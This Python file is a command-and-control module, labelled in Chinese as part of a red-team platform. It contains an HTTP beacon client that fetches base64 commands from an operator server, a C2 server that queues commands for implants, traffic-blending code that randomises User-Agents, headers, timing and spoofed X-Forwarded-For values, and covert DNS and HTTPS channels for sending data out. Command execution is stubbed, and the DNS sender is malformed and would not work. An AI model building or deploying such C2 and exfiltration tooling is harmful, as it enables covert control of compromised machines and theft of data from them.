#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🌐 C2通訊模組 - 專業紅隊技術平台
版本: 1.0
功能: Beacon行為修改、HTTP偽裝、隨機延遲、多協議支持
"""

import os
import sys
import json
import time
import random
import base64
import hashlib
import threading
import socket
import ssl
import urllib.parse
from datetime import datetime
from typing import Dict, List, Tuple, Optional, Any
from dataclasses import dataclass
import requests
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib3

# 禁用SSL警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 自定義模組
from rich.console import Console
from rich.table import Table
from rich.progress import Progress
from rich.panel import Panel
from rich.text import Text

console = Console()

@dataclass
class BeaconConfig:
    """Beacon配置結構"""
    beacon_id: str
    server_url: str
    protocol: str
    jitter: int
    sleep_time: int
    user_agent: str
    headers: Dict[str, str]
    encryption: str
    metadata: Dict[str, Any]

@dataclass
class C2Message:
    """C2消息結構"""
    message_id: str
    beacon_id: str
    message_type: str
    payload: bytes
    timestamp: datetime
    encrypted: bool
    metadata: Dict[str, Any]

class BeaconBehaviorModifier:
    """Beacon行為修改器"""
    
    def __init__(self):
        self.console = Console()
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        ]
        
        self.http_headers = {
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        }
    
    def modify_beacon_behavior(self, config: BeaconConfig) -> BeaconConfig:
        """修改beacon行為"""
        try:
            # 隨機化User-Agent
            config.user_agent = random.choice(self.user_agents)
            
            # 添加隨機HTTP頭
            config.headers.update(self._generate_random_headers())
            
            # 隨機化睡眠時間
            config.sleep_time = random.randint(config.sleep_time - config.jitter, config.sleep_time + config.jitter)
            
            # 隨機化beacon ID
            config.beacon_id = self._generate_random_beacon_id()
            
            self.console.print("✅ Beacon行為修改完成", style="green")
            return config
            
        except Exception as e:
            self.console.print(f"❌ 修改beacon行為失敗: {e}", style="red")
            return config
    
    def _generate_random_headers(self) -> Dict[str, str]:
        """生成隨機HTTP頭"""
        headers = self.http_headers.copy()
        
        # 隨機添加一些額外的頭
        additional_headers = {
            'Cache-Control': random.choice(['no-cache', 'max-age=0', 'private']),
            'Pragma': random.choice(['no-cache', '']),
            'X-Requested-With': random.choice(['XMLHttpRequest', '']),
            'X-Forwarded-For': f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}"
        }
        
        # 隨機選擇一些頭
        for key, value in additional_headers.items():
            if random.random() > 0.5:
                headers[key] = value
        
        return headers
    
    def _generate_random_beacon_id(self) -> str:
        """生成隨機beacon ID"""
        return hashlib.md5(str(random.random()).encode()).hexdigest()[:8]

class HTTPBeaconClient:
    """HTTP Beacon客戶端"""
    
    def __init__(self, config: BeaconConfig):
        self.config = config
        self.console = Console()
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update(config.headers)
        self.session.headers['User-Agent'] = config.user_agent
    
    def send_beacon(self, payload: bytes = None) -> Optional[bytes]:
        """發送beacon"""
        try:
            # 準備請求數據
            data = {
                'beacon_id': self.config.beacon_id,
                'timestamp': datetime.now().isoformat(),
                'platform': 'windows',
                'arch': 'x64'
            }
            
            if payload:
                data['payload'] = base64.b64encode(payload).decode()
            
            # 發送POST請求
            response = self.session.post(
                self.config.server_url,
                json=data,
                timeout=30
            )
            
            if response.status_code == 200:
                response_data = response.json()
                if 'command' in response_data:
                    return base64.b64decode(response_data['command'])
                return None
            else:
                self.console.print(f"❌ Beacon發送失敗: {response.status_code}", style="red")
                return None
                
        except Exception as e:
            self.console.print(f"❌ Beacon發送錯誤: {e}", style="red")
            return None
    
    def execute_command(self, command: bytes) -> bytes:
        """執行命令並返回結果"""
        try:
            # 這裡應該執行實際的命令
            # 為了演示，我們返回一個模擬的結果
            result = f"Command executed: {command.decode()}".encode()
            return result
            
        except Exception as e:
            return f"Error: {str(e)}".encode()

class C2Server:
    """C2服務器"""
    
    def __init__(self, host: str = '0.0.0.0', port: int = 8080):
        self.host = host
        self.port = port
        self.console = Console()
        self.beacons = {}
        self.commands = {}
        self.server = None
    
    def start_server(self):
        """啟動C2服務器"""
        try:
            class C2RequestHandler(BaseHTTPRequestHandler):
                def do_POST(self):
                    self.server.c2_server.handle_beacon(self)
                
                def do_GET(self):
                    self.server.c2_server.handle_get_request(self)
                
                def log_message(self, format, *args):
                    # 禁用默認日誌
                    pass
            
            # 創建服務器
            self.server = HTTPServer((self.host, self.port), C2RequestHandler)
            self.server.c2_server = self
            
            self.console.print(f"✅ C2服務器啟動成功: {self.host}:{self.port}", style="green")
            
            # 啟動服務器線程
            server_thread = threading.Thread(target=self.server.serve_forever)
            server_thread.daemon = True
            server_thread.start()
            
        except Exception as e:
            self.console.print(f"❌ 啟動C2服務器失敗: {e}", style="red")
    
    def handle_beacon(self, handler):
        """處理beacon請求"""
        try:
            # 讀取請求數據
            content_length = int(handler.headers['Content-Length'])
            post_data = handler.rfile.read(content_length)
            
            # 解析JSON數據
            data = json.loads(post_data.decode())
            beacon_id = data.get('beacon_id')
            
            # 記錄beacon
            self.beacons[beacon_id] = {
                'last_seen': datetime.now(),
                'platform': data.get('platform'),
                'arch': data.get('arch'),
                'payload': data.get('payload')
            }
            
            # 檢查是否有待執行的命令
            if beacon_id in self.commands:
                command = self.commands[beacon_id]
                del self.commands[beacon_id]
                
                response = {
                    'command': base64.b64encode(command).decode()
                }
            else:
                response = {
                    'status': 'ok'
                }
            
            # 發送響應
            handler.send_response(200)
            handler.send_header('Content-type', 'application/json')
            handler.end_headers()
            handler.wfile.write(json.dumps(response).encode())
            
        except Exception as e:
            self.console.print(f"❌ 處理beacon失敗: {e}", style="red")
            handler.send_response(500)
            handler.end_headers()
    
    def handle_get_request(self, handler):
        """處理GET請求"""
        try:
            handler.send_response(200)
            handler.send_header('Content-type', 'text/html')
            handler.end_headers()
            
            # 返回一個簡單的HTML頁面
            html = """
            <!DOCTYPE html>
            <html>
            <head>
                <title>Server Status</title>
            </head>
            <body>
                <h1>C2 Server Running</h1>
                <p>Status: Active</p>
            </body>
            </html>
            """
            handler.wfile.write(html.encode())
            
        except Exception as e:
            self.console.print(f"❌ 處理GET請求失敗: {e}", style="red")
    
    def send_command(self, beacon_id: str, command: str):
        """發送命令到指定beacon"""
        try:
            self.commands[beacon_id] = command.encode()
            self.console.print(f"✅ 命令已發送到beacon {beacon_id}", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 發送命令失敗: {e}", style="red")
    
    def list_beacons(self):
        """列出所有beacon"""
        if not self.beacons:
            self.console.print("📭 暫無活躍beacon", style="yellow")
            return
        
        table = Table(title="活躍Beacon列表")
        table.add_column("Beacon ID", style="cyan")
        table.add_column("平台", style="green")
        table.add_column("架構", style="yellow")
        table.add_column("最後活動", style="magenta")
        
        for beacon_id, info in self.beacons.items():
            table.add_row(
                beacon_id,
                info['platform'],
                info['arch'],
                info['last_seen'].strftime("%Y-%m-%d %H:%M:%S")
            )
        
        self.console.print(table)

class DNSBeaconClient:
    """DNS Beacon客戶端"""
    
    def __init__(self, config: BeaconConfig):
        self.config = config
        self.console = Console()
    
    def send_dns_query(self, data: str) -> bool:
        """發送DNS查詢"""
        try:
            # 構建DNS查詢
            encoded_data = base64.b64encode(data.encode()).decode()
            query = f"{encoded_data}.{self.config.server_url}"
            
            # 發送DNS查詢
            import socket
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(5)
            
            # 發送到DNS服務器
            sock.sendto(query.encode(), (self.config.server_url, 53))
            
            sock.close()
            return True
            
        except Exception as e:
            self.console.print(f"❌ DNS查詢失敗: {e}", style="red")
            return False

class CovertChannelManager:
    """隱蔽通道管理器"""
    
    def __init__(self):
        self.console = Console()
        self.channels = {}
    
    def create_dns_tunnel(self, domain: str, subdomain: str = None) -> str:
        """創建DNS隧道"""
        try:
            if subdomain is None:
                subdomain = hashlib.md5(str(random.random()).encode()).hexdigest()[:8]
            
            tunnel_domain = f"{subdomain}.{domain}"
            self.channels['dns'] = {
                'type': 'dns',
                'domain': tunnel_domain,
                'created': datetime.now()
            }
            
            self.console.print(f"✅ DNS隧道創建成功: {tunnel_domain}", style="green")
            return tunnel_domain
            
        except Exception as e:
            self.console.print(f"❌ 創建DNS隧道失敗: {e}", style="red")
            return ""
    
    def create_https_tunnel(self, url: str) -> str:
        """創建HTTPS隧道"""
        try:
            tunnel_url = f"{url}/api/covert"
            self.channels['https'] = {
                'type': 'https',
                'url': tunnel_url,
                'created': datetime.now()
            }
            
            self.console.print(f"✅ HTTPS隧道創建成功: {tunnel_url}", style="green")
            return tunnel_url
            
        except Exception as e:
            self.console.print(f"❌ 創建HTTPS隧道失敗: {e}", style="red")
            return ""
    
    def send_covert_message(self, channel_type: str, message: str) -> bool:
        """通過隱蔽通道發送消息"""
        try:
            if channel_type not in self.channels:
                self.console.print(f"❌ 通道 {channel_type} 不存在", style="red")
                return False
            
            channel = self.channels[channel_type]
            
            if channel['type'] == 'dns':
                # 通過DNS發送
                client = DNSBeaconClient(BeaconConfig(
                    beacon_id="covert",
                    server_url=channel['domain'],
                    protocol="dns",
                    jitter=0,
                    sleep_time=0,
                    user_agent="",
                    headers={},
                    encryption="none",
                    metadata={}
                ))
                return client.send_dns_query(message)
            
            elif channel['type'] == 'https':
                # 通過HTTPS發送
                encoded_message = base64.b64encode(message.encode()).decode()
                data = {
                    'message': encoded_message,
                    'timestamp': datetime.now().isoformat()
                }
                
                response = requests.post(channel['url'], json=data, verify=False)
                return response.status_code == 200
            
            return False
            
        except Exception as e:
            self.console.print(f"❌ 發送隱蔽消息失敗: {e}", style="red")
            return False

class C2CommunicationModule:
    """C2通訊模組主類"""
    
    def __init__(self):
        self.console = Console()
        self.behavior_modifier = BeaconBehaviorModifier()
        self.c2_server = None
        self.covert_manager = CovertChannelManager()
        self.active_beacons = {}
    
    def display_banner(self):
        """顯示橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════════════════════╗
║                    🌐 C2通訊模組 - 專業紅隊技術平台                        ║
║                                                                              ║
║  🌐 Beacon修改    🖥️ C2服務器    🔒 隱蔽通道    📡 多協議支持    ║
║                                                                              ║
║  版本: 1.0 | 作者: AI滲透司令部 | 功能: 專業級C2通訊與隱蔽技術              ║
╚══════════════════════════════════════════════════════════════════════════════╝
        """
        self.console.print(Panel(banner, style="bold blue"))
    
    def display_main_menu(self):
        """顯示主選單"""
        menu = """
🌐 C2通訊模組主選單

1.  🌐 Beacon行為修改
    - 隨機化User-Agent
    - 修改HTTP頭
    - 調整睡眠時間
    
2.  🖥️ C2服務器管理
    - 啟動C2服務器
    - 管理beacon
    - 發送命令
    
3.  🔒 隱蔽通道
    - DNS隧道
    - HTTPS隧道
    - 隱蔽通訊
    
4.  📡 多協議支持
    - HTTP/HTTPS
    - DNS
    - 自定義協議
    
5.  📊 通訊監控
    - 查看活躍連接
    - 分析流量模式
    - 日誌記錄
    
6.  🔧 高級功能
    - 流量混淆
    - 協議偽裝
    - 自動化腳本
    
0.  🚪 返回主系統
        """
        
        self.console.print(Panel(menu, title="主選單", style="cyan"))
    
    def beacon_behavior_menu(self):
        """Beacon行為修改選單"""
        while True:
            self.console.print("\n🌐 Beacon行為修改選單")
            self.console.print("1. 創建新Beacon配置")
            self.console.print("2. 修改現有Beacon")
            self.console.print("3. 隨機化行為")
            self.console.print("4. 查看Beacon列表")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._create_beacon_config()
            elif choice == "2":
                self._modify_beacon_config()
            elif choice == "3":
                self._randomize_beacon_behavior()
            elif choice == "4":
                self._show_beacon_list()
            elif choice == "0":
                break
    
    def _create_beacon_config(self):
        """創建新的Beacon配置"""
        try:
            beacon_id = input("請輸入Beacon ID: ").strip()
            server_url = input("請輸入服務器URL: ").strip()
            protocol = input("請輸入協議 (http/https/dns): ").strip()
            sleep_time = int(input("請輸入睡眠時間(秒): ") or "30")
            jitter = int(input("請輸入抖動時間(秒): ") or "5")
            
            config = BeaconConfig(
                beacon_id=beacon_id,
                server_url=server_url,
                protocol=protocol,
                jitter=jitter,
                sleep_time=sleep_time,
                user_agent="",
                headers={},
                encryption="none",
                metadata={}
            )
            
            # 修改行為
            modified_config = self.behavior_modifier.modify_beacon_behavior(config)
            
            # 保存配置
            self.active_beacons[beacon_id] = modified_config
            
            self.console.print("✅ Beacon配置創建成功", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 創建配置失敗: {e}", style="red")
    
    def _modify_beacon_config(self):
        """修改現有Beacon配置"""
        try:
            beacon_id = input("請輸入要修改的Beacon ID: ").strip()
            
            if beacon_id not in self.active_beacons:
                self.console.print("❌ Beacon不存在", style="red")
                return
            
            config = self.active_beacons[beacon_id]
            
            # 修改配置
            new_sleep = input(f"請輸入新的睡眠時間 (當前: {config.sleep_time}): ").strip()
            if new_sleep:
                config.sleep_time = int(new_sleep)
            
            new_jitter = input(f"請輸入新的抖動時間 (當前: {config.jitter}): ").strip()
            if new_jitter:
                config.jitter = int(new_jitter)
            
            # 重新修改行為
            modified_config = self.behavior_modifier.modify_beacon_behavior(config)
            self.active_beacons[beacon_id] = modified_config
            
            self.console.print("✅ Beacon配置修改成功", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 修改配置失敗: {e}", style="red")
    
    def _randomize_beacon_behavior(self):
        """隨機化Beacon行為"""
        try:
            for beacon_id, config in self.active_beacons.items():
                modified_config = self.behavior_modifier.modify_beacon_behavior(config)
                self.active_beacons[beacon_id] = modified_config
            
            self.console.print("✅ 所有Beacon行為已隨機化", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 隨機化失敗: {e}", style="red")
    
    def _show_beacon_list(self):
        """顯示Beacon列表"""
        if not self.active_beacons:
            self.console.print("📭 暫無Beacon配置", style="yellow")
            return
        
        table = Table(title="Beacon配置列表")
        table.add_column("Beacon ID", style="cyan")
        table.add_column("服務器URL", style="green")
        table.add_column("協議", style="yellow")
        table.add_column("睡眠時間", style="magenta")
        table.add_column("抖動時間", style="blue")
        
        for beacon_id, config in self.active_beacons.items():
            table.add_row(
                beacon_id,
                config.server_url,
                config.protocol,
                str(config.sleep_time),
                str(config.jitter)
            )
        
        self.console.print(table)
    
    def c2_server_menu(self):
        """C2服務器管理選單"""
        while True:
            self.console.print("\n🖥️ C2服務器管理選單")
            self.console.print("1. 啟動C2服務器")
            self.console.print("2. 查看活躍Beacon")
            self.console.print("3. 發送命令")
            self.console.print("4. 停止服務器")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._start_c2_server()
            elif choice == "2":
                self._show_active_beacons()
            elif choice == "3":
                self._send_command()
            elif choice == "4":
                self._stop_c2_server()
            elif choice == "0":
                break
    
    def _start_c2_server(self):
        """啟動C2服務器"""
        try:
            host = input("請輸入監聽地址 (預設: 0.0.0.0): ").strip() or "0.0.0.0"
            port = int(input("請輸入監聽端口 (預設: 8080): ").strip() or "8080")
            
            self.c2_server = C2Server(host, port)
            self.c2_server.start_server()
            
            self.console.print(f"✅ C2服務器已啟動: {host}:{port}", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 啟動服務器失敗: {e}", style="red")
    
    def _show_active_beacons(self):
        """顯示活躍Beacon"""
        if self.c2_server:
            self.c2_server.list_beacons()
        else:
            self.console.print("❌ C2服務器未啟動", style="red")
    
    def _send_command(self):
        """發送命令"""
        try:
            if not self.c2_server:
                self.console.print("❌ C2服務器未啟動", style="red")
                return
            
            beacon_id = input("請輸入Beacon ID: ").strip()
            command = input("請輸入命令: ").strip()
            
            self.c2_server.send_command(beacon_id, command)
            
        except Exception as e:
            self.console.print(f"❌ 發送命令失敗: {e}", style="red")
    
    def _stop_c2_server(self):
        """停止C2服務器"""
        if self.c2_server:
            self.c2_server.server.shutdown()
            self.c2_server = None
            self.console.print("✅ C2服務器已停止", style="green")
        else:
            self.console.print("❌ C2服務器未啟動", style="red")
    
    def covert_channel_menu(self):
        """隱蔽通道選單"""
        while True:
            self.console.print("\n🔒 隱蔽通道選單")
            self.console.print("1. 創建DNS隧道")
            self.console.print("2. 創建HTTPS隧道")
            self.console.print("3. 發送隱蔽消息")
            self.console.print("4. 查看通道列表")
            self.console.print("0. 返回主選單")
            
            choice = input("\n請選擇操作: ").strip()
            
            if choice == "1":
                self._create_dns_tunnel()
            elif choice == "2":
                self._create_https_tunnel()
            elif choice == "3":
                self._send_covert_message()
            elif choice == "4":
                self._show_channel_list()
            elif choice == "0":
                break
    
    def _create_dns_tunnel(self):
        """創建DNS隧道"""
        try:
            domain = input("請輸入域名: ").strip()
            subdomain = input("請輸入子域名 (可選): ").strip() or None
            
            tunnel_domain = self.covert_manager.create_dns_tunnel(domain, subdomain)
            if tunnel_domain:
                self.console.print(f"✅ DNS隧道創建成功: {tunnel_domain}", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 創建DNS隧道失敗: {e}", style="red")
    
    def _create_https_tunnel(self):
        """創建HTTPS隧道"""
        try:
            url = input("請輸入HTTPS URL: ").strip()
            
            tunnel_url = self.covert_manager.create_https_tunnel(url)
            if tunnel_url:
                self.console.print(f"✅ HTTPS隧道創建成功: {tunnel_url}", style="green")
            
        except Exception as e:
            self.console.print(f"❌ 創建HTTPS隧道失敗: {e}", style="red")
    
    def _send_covert_message(self):
        """發送隱蔽消息"""
        try:
            channel_type = input("請輸入通道類型 (dns/https): ").strip()
            message = input("請輸入消息: ").strip()
            
            success = self.covert_manager.send_covert_message(channel_type, message)
            if success:
                self.console.print("✅ 隱蔽消息發送成功", style="green")
            else:
                self.console.print("❌ 隱蔽消息發送失敗", style="red")
            
        except Exception as e:
            self.console.print(f"❌ 發送隱蔽消息失敗: {e}", style="red")
    
    def _show_channel_list(self):
        """顯示通道列表"""
        if not self.covert_manager.channels:
            self.console.print("📭 暫無隱蔽通道", style="yellow")
            return
        
        table = Table(title="隱蔽通道列表")
        table.add_column("類型", style="cyan")
        table.add_column("地址", style="green")
        table.add_column("創建時間", style="yellow")
        
        for channel_type, channel in self.covert_manager.channels.items():
            address = channel.get('domain', channel.get('url', 'Unknown'))
            table.add_row(
                channel['type'],
                address,
                channel['created'].strftime("%Y-%m-%d %H:%M:%S")
            )
        
        self.console.print(table)
    
    def run(self):
        """運行C2通訊模組"""
        self.display_banner()
        
        while True:
            self.display_main_menu()
            choice = input("\n請選擇功能 (0-6): ").strip()
            
            if choice == "1":
                self.beacon_behavior_menu()
            elif choice == "2":
                self.c2_server_menu()
            elif choice == "3":
                self.covert_channel_menu()
            elif choice == "4":
                self.console.print("📡 多協議支持功能開發中...", style="yellow")
            elif choice == "5":
                self.console.print("📊 通訊監控功能開發中...", style="yellow")
            elif choice == "6":
                self.console.print("🔧 高級功能開發中...", style="yellow")
            elif choice == "0":
                self.console.print("👋 返回主系統", style="green")
                break
            else:
                self.console.print("❌ 無效選擇", style="red")

def main():
    """主函數"""
    try:
        module = C2CommunicationModule()
        module.run()
    except KeyboardInterrupt:
        console.print("\n👋 程式已停止", style="yellow")
    except Exception as e:
        console.print(f"❌ 程式錯誤: {e}", style="red")

if __name__ == "__main__":
    main()
